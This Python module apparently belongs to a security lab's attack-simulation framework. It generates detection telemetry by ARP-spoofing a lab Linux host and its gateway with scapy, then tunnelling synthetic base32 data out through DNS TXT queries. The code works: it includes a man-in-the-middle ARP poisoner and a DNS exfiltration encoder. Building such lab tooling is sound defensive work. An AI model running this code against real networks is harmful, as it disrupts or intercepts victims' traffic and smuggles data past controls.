"""Network scenario on lab-internal: ARP spoofing (T1557.002) -> DNS tunnelling (T1071.004).

Runs from the laptop's lab-internal leg (10.10.20.50), because ARP only works inside one layer-2 segment.
1. ARP spoofing: tell LNX-APP01 that the gateway (10.10.20.1) is at our MAC, and the gateway that LNX-APP01 is at
   our MAC, every 2 s for 60 s; then send the true MACs back. The laptop does not forward packets, so LNX-APP01
   loses its route for about a minute (its log shipping catches up afterwards).
2. DNS tunnelling: send a synthetic text, base32 in long labels, as TXT queries to the OPNsense resolver.
Expected logs: OPNsense "arp: 10.10.20.30 moved from <mac> to <mac>" (system log; must be forwarded, see README)
and Unbound query log lines with long, high-entropy names; Suricata may add DNS alerts.
"""

import base64
import os
import random
import socket
import struct
import time

from ..config import LabConfig, check_target
from ..runlog import Run

QTYPE = {"A": 1, "TXT": 16}
SYNTHETIC_DATA = (b"TRIAD lab exfil test - synthetic data only. " * 100)[:4096]


def dns_query(name: str, qtype: str = "A") -> bytes:
    """A plain DNS query packet (RFC 1035): header, one question, recursion desired."""
    header = struct.pack(">HHHHHH", int.from_bytes(os.urandom(2), "big"), 0x0100, 1, 0, 0, 0)
    labels = b"".join(bytes([len(p)]) + p.encode("ascii") for p in name.rstrip(".").split("."))
    return header + labels + b"\x00" + struct.pack(">HH", QTYPE[qtype], 1)


def tunnel_names(data: bytes, domain: str, label_len: int = 50) -> list[str]:
    """Split data into query names: <seq>.<chunk>.<domain>, chunk = 50 base32 characters (DNS limit 63)."""
    encoded = base64.b32encode(data).decode().rstrip("=").lower()
    chunks = [encoded[i:i + label_len] for i in range(0, len(encoded), label_len)]
    return [f"{n:04d}.{chunk}.{domain}" for n, chunk in enumerate(chunks)]


def send_queries(cfg: LabConfig, names: list[str], qtype: str, rate: float) -> int:
    resolver = check_target(cfg.gateway_ip)
    sent = 0
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.bind((cfg.internal_ip, 0))
        s.settimeout(1.0)
        for name in names:
            s.sendto(dns_query(name, qtype), (resolver, 53))
            sent += 1
            try:
                s.recvfrom(512)       # answers (NXDOMAIN/SERVFAIL) are read only to keep the socket clean
            except TimeoutError:
                pass
            time.sleep(1.0 / rate)
    return sent


def _iface(cfg: LabConfig):
    from scapy.all import conf

    for iface in conf.ifaces.values():
        if getattr(iface, "ip", None) == cfg.internal_ip:
            return iface
    raise RuntimeError(f"no network adapter has {cfg.internal_ip}: is the lab-internal leg enabled?")


def arp_spoof(cfg: LabConfig, seconds: int = 60) -> None:
    from scapy.all import ARP, Ether, get_if_hwaddr, getmacbyip, sendp

    victim, gateway = check_target(cfg.linux_ip), check_target(cfg.gateway_ip)
    iface = _iface(cfg)
    ours = get_if_hwaddr(iface)
    victim_mac, gateway_mac = getmacbyip(victim), getmacbyip(gateway)
    if not victim_mac or not gateway_mac:
        raise RuntimeError("could not resolve the real MACs of LNX-APP01 and the gateway")
    lie_to_victim = Ether(dst=victim_mac) / ARP(op=2, psrc=gateway, hwsrc=ours, pdst=victim, hwdst=victim_mac)
    lie_to_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=victim, hwsrc=ours, pdst=gateway, hwdst=gateway_mac)
    try:
        end = time.time() + seconds
        while time.time() < end:
            sendp([lie_to_victim, lie_to_gateway], iface=iface, verbose=False)
            time.sleep(2)
    finally:
        restore_arp(cfg, victim_mac, gateway_mac)


def restore_arp(cfg: LabConfig, victim_mac: str | None = None, gateway_mac: str | None = None) -> None:
    """Send the true MACs five times, so both caches are correct again (also used by reset)."""
    from scapy.all import ARP, Ether, getmacbyip, sendp

    victim, gateway = cfg.linux_ip, cfg.gateway_ip
    iface = _iface(cfg)
    victim_mac = victim_mac or getmacbyip(victim)
    gateway_mac = gateway_mac or getmacbyip(gateway)
    if not victim_mac or not gateway_mac:
        print("    WARNING could not resolve MACs to restore ARP; caches expire by themselves")
        return
    fix_victim = Ether(dst=victim_mac) / ARP(op=2, psrc=gateway, hwsrc=gateway_mac, pdst=victim, hwdst=victim_mac)
    fix_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=victim, hwsrc=victim_mac, pdst=gateway, hwdst=gateway_mac)
    sendp([fix_victim, fix_gateway], iface=iface, count=5, inter=0.5, verbose=False)


def run_attack(cfg: LabConfig, run: Run, secrets: dict) -> None:
    with run.stage("arp_spoofing", "T1557.002"):
        arp_spoof(cfg)
    with run.stage("dns_tunnelling", "T1071.004"):
        sent = send_queries(cfg, tunnel_names(SYNTHETIC_DATA, cfg.tunnel_domain), "TXT", rate=5)
        print(f"    tunnel queries sent: {sent}")


def run_benign(cfg: LabConfig, secrets: dict, until: float) -> None:
    """Ordinary lookups of short, known names, a few per minute."""
    rng = random.Random()  # noqa: S311  (timing jitter, not security)
    names = [f"dc01.{cfg.domain}", f"lnx-app01.{cfg.domain}", f"shop.{cfg.domain}", cfg.domain,
             "www.microsoft.com", "updates.ubuntu.com", "time.windows.com", "github.com"]
    while time.time() < until:
        send_queries(cfg, rng.sample(names, 3), "A", rate=1)
        time.sleep(rng.uniform(10, 40))


def reset(cfg: LabConfig, secrets: dict) -> None:
    restore_arp(cfg)
